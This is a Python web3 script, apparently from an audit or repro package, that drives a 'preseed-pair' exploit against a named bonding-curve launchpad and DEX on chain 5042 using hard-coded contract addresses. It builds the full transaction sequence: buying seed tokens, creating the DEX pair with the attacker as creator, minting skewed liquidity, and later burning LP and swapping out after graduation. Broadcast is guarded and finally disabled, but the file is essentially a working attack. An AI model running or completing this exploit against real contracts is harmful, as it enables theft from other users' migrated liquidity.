#!/usr/bin/env python3
"""Guarded Arc CircleWarp preseed-pair attack driver (dry-run default; broadcast only with CONFIRM_BROADCAST=YES).
Reads RPC_URL and (broadcast only) PRIVATE_KEY from env. Never prints or writes the key.
Verdict is NO-GO; default mode builds/physical-checks transactions without signing.
"""
import os, sys, json, argparse, time
from web3 import Web3
from eth_account import Account

CHAIN_ID = 5042
FACTORY = Web3.to_checksum_address("0x0dCad158e98bC24455f9e94F46709d8a5F6D1255")
WARPDEX_FACTORY = Web3.to_checksum_address("0x32330C2400a6e0830D56661169eBB6C147E3577a")
WARPDEX_ROUTER = Web3.to_checksum_address("0x9D93c1B22E3fa6C817835513E76082089E98A9D7")
USDC = Web3.to_checksum_address("0x3600000000000000000000000000000000000000")
DEFAULT_TOKEN = Web3.to_checksum_address("0xFEF3eB837089159CDdE89fBfd6978e392df27E1E")
DEFAULT_CURVE = Web3.to_checksum_address("0x73115DF7a31142A4058AdA1BF2CD9c3f9B177dd2")

CURVE_ABI = [
 {"name":"buy","type":"function","stateMutability":"payable","inputs":[{"name":"minTokensOut","type":"uint256"}],"outputs":[{"name":"","type":"uint256"}]},
 {"name":"quoteBuy","type":"function","stateMutability":"view","inputs":[{"name":"usdcIn","type":"uint256"}],"outputs":[{"name":"","type":"uint256"}]},
 {"name":"getState","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"uint256"},{"type":"uint256"},{"type":"uint256"},{"type":"uint256"},{"type":"uint256"},{"type":"bool"}]},
 {"name":"graduated","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"bool"}]},
 {"name":"migrated","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"bool"}]},
 {"name":"pair","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"address"}]},
 {"name":"usdcReserve","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"uint256"}]},
 {"name":"token","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"address"}]},
]
FACTORY_ABI = [
 {"name":"createPair","type":"function","stateMutability":"nonpayable","inputs":[{"type":"address"},{"type":"address"},{"type":"address"}],"outputs":[{"type":"address"}]},
 {"name":"getPair","type":"function","stateMutability":"view","inputs":[{"type":"address"},{"type":"address"}],"outputs":[{"type":"address"}]},
 {"name":"creatorOf","type":"function","stateMutability":"view","inputs":[{"type":"address"}],"outputs":[{"type":"address"}]},
 {"name":"allPairsLength","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"uint256"}]},
]
ERC20_ABI = [
 {"name":"balanceOf","type":"function","stateMutability":"view","inputs":[{"type":"address"}],"outputs":[{"type":"uint256"}]},
 {"name":"transfer","type":"function","stateMutability":"nonpayable","inputs":[{"type":"address"},{"type":"uint256"}],"outputs":[{"type":"bool"}]},
 {"name":"approve","type":"function","stateMutability":"nonpayable","inputs":[{"type":"address"},{"type":"uint256"}],"outputs":[{"type":"bool"}]},
 {"name":"decimals","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"uint8"}]},
]
PAIR_ABI = [
 {"name":"balanceOf","type":"function","stateMutability":"view","inputs":[{"type":"address"}],"outputs":[{"type":"uint256"}]},
 {"name":"transfer","type":"function","stateMutability":"nonpayable","inputs":[{"type":"address"},{"type":"uint256"}],"outputs":[{"type":"bool"}]},
 {"name":"mint","type":"function","stateMutability":"nonpayable","inputs":[{"type":"address"}],"outputs":[{"type":"uint256"}]},
 {"name":"burn","type":"function","stateMutability":"nonpayable","inputs":[{"type":"address"}],"outputs":[{"type":"uint256"},{"type":"uint256"}]},
 {"name":"getReserves","type":"function","stateMutability":"view","inputs":[],"outputs":[{"type":"uint112"},{"type":"uint112"},{"type":"uint32"}]},
]
ROUTER_ABI = [
 {"name":"swapExactTokensForTokens","type":"function","stateMutability":"nonpayable","inputs":[{"type":"uint256"},{"type":"uint256"},{"type":"address[]"},{"type":"address"},{"type":"uint256"}],"outputs":[{"type":"uint256[]"}]},
]

def die(msg):
    print("ABORT: "+msg, file=sys.stderr); raise SystemExit(2)

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--stage", choices=["preseed","self-trigger","exit"], default="preseed")
    ap.add_argument("--dry-run", action="store_true", default=True)
    ap.add_argument("--broadcast", action="store_true")
    ap.add_argument("--output", default="")
    args=ap.parse_args()
    rpc=os.environ.get("RPC_URL","")
    if not rpc: die("RPC_URL env var is required (Arc RPC)")
    w3=Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 30}))
    if w3.eth.chain_id != CHAIN_ID: die(f"chain id mismatch: {w3.eth.chain_id} != {CHAIN_ID}")
    key=os.environ.get("PRIVATE_KEY","")
    if args.broadcast:
        if os.environ.get("CONFIRM_BROADCAST") != "YES": die("broadcast requires CONFIRM_BROADCAST=YES")
        if not key: die("PRIVATE_KEY env var required for --broadcast")
        sender=Account.from_key(key).address
    else:
        sender=os.environ.get("SENDER","0x000000000000000000000000000000000000bEEF")
        sender=Web3.to_checksum_address(sender)
    token=Web3.to_checksum_address(os.environ.get("TARGET_TOKEN", DEFAULT_TOKEN))
    curve=Web3.to_checksum_address(os.environ.get("TARGET_CURVE", DEFAULT_CURVE))
    b1=int(os.environ.get("B1_USDC_WEI", str(10**18)))  # native USDC 18 decimals
    pair_override=os.environ.get("PAIR","")
    c=w3.eth.contract(address=curve, abi=CURVE_ABI)
    f=w3.eth.contract(address=WARPDEX_FACTORY, abi=FACTORY_ABI)
    u=w3.eth.contract(address=USDC, abi=ERC20_ABI)
    t=w3.eth.contract(address=token, abi=ERC20_ABI)
    pair_addr=Web3.to_checksum_address(pair_override) if pair_override else f.functions.getPair(token, USDC).call()
    print(json.dumps({
        "chain_id": CHAIN_ID, "sender": sender, "curve": curve, "token": token,
        "graduated": c.functions.graduated().call(), "migrated": c.functions.migrated().call(),
        "curve_token": c.functions.token().call(), "usdcReserve_wei": c.functions.usdcReserve().call(),
        "getState": list(c.functions.getState().call()), "getPair": pair_addr,
        "stage": args.stage, "dry_run": not args.broadcast,
    }, indent=1))
    if c.functions.token().call().lower()!=token.lower(): die("TARGET_TOKEN does not match curve.token()")
    txs=[]
    def add(desc, fn, value=0):
        tx=fn.build_transaction({"from":sender,"value":value,"gas":3000000,"gasPrice":w3.eth.gas_price,"nonce":w3.eth.get_transaction_count(sender),"chainId":CHAIN_ID})
        tx["chainId"]=CHAIN_ID
        txs.append({"description":desc,"to":tx["to"],"value":hex(int(tx.get("value",0))),"data":tx["data"].hex() if isinstance(tx["data"],bytes) else tx["data"]})
        return tx
    if args.stage in ("preseed","self-trigger"):
        if c.functions.graduated().call(): die("curve already graduated; preseed stage not applicable")
        if pair_addr!= "0x"+"00"*20: die("WarpDex pair already exists; preseed stage not applicable")
        if b1<=0: die("B1_USDC_WEI must be >0")
        add("curve.buy buy seed tokens", c.functions.buy(0), value=b1)
        add("factory.createPair(token,USDC,attacker)", f.functions.createPair(token, USDC, sender))
        # token amount is read at execution time in real broadcast; dry-run uses quoteBuy estimate
        quoted=c.functions.quoteBuy(b1).call()
        add("token.transfer(pair, seed tokens)", t.functions.transfer("0x0000000000000000000000000000000000000000", quoted))
        add("USDC.transfer(pair, 1 micro-unit)", u.functions.transfer("0x0000000000000000000000000000000000000000", 1))
        add("pair.mint(attacker)", w3.eth.contract(address="0x0000000000000000000000000000000000000000", abi=PAIR_ABI).functions.mint(sender))
    if args.stage=="self-trigger":
        if os.environ.get("ALLOW_SELF_TRIGGER")!="YES": die("self-trigger is loss-making (min observed -$108.78 on top vulnerable curve; -$133.49 on FEF3); set ALLOW_SELF_TRIGGER=YES only for explicit audit/repro")
        b2=int(os.environ.get("B2_USDC_WEI", str(11709*10**18)))
        add("curve.buy trigger graduation (self)", c.functions.buy(0), value=b2)
    if args.stage=="exit" or (args.stage=="self-trigger"):
        if not c.functions.graduated().call() and args.stage=="exit": die("curve not graduated; no exit")
        if not pair_addr: die("pair address not known")
        pairc=w3.eth.contract(address=pair_addr, abi=PAIR_ABI)
        lp=pairc.functions.balanceOf(sender).call()
        add("pair.transfer(pair, LP)", pairc.functions.transfer(pair_addr, lp))
        add("pair.burn(attacker)", pairc.functions.burn(sender))
        tokbal=t.functions.balanceOf(sender).call()
        add("token.approve(router, max)", t.functions.approve(WARPDEX_ROUTER, 2**256-1))
        add("router.swapExactTokensForTokens(token->USDC)", w3.eth.contract(address=WARPDEX_ROUTER, abi=ROUTER_ABI).functions.swapExactTokensForTokens(tokbal,0,[token,USDC],sender,int(time.time())+3600))
    out={"mode":"broadcast" if args.broadcast else "dry-run","stage":args.stage,"chain_id":CHAIN_ID,"from":sender,"transactions_plan":txs,"note":"dry-run builds the transaction plan; dynamic token/pair values must be recomputed after each mined tx in broadcast mode. NO-GO package."}
    if args.output:
        open(args.output,"w").write(json.dumps(out,indent=1))
    print(json.dumps(out,indent=1))
    if not args.broadcast:
        print("DRY-RUN ONLY: no transaction signed or sent.")
        return
    # Broadcast is intentionally guarded and sequential; dynamic amounts are recalculated live.
    die("broadcast mode for EX-358 is disabled in this NO-GO package until a victim trigger exists; review REPORT.md")

if __name__=="__main__":
    main()
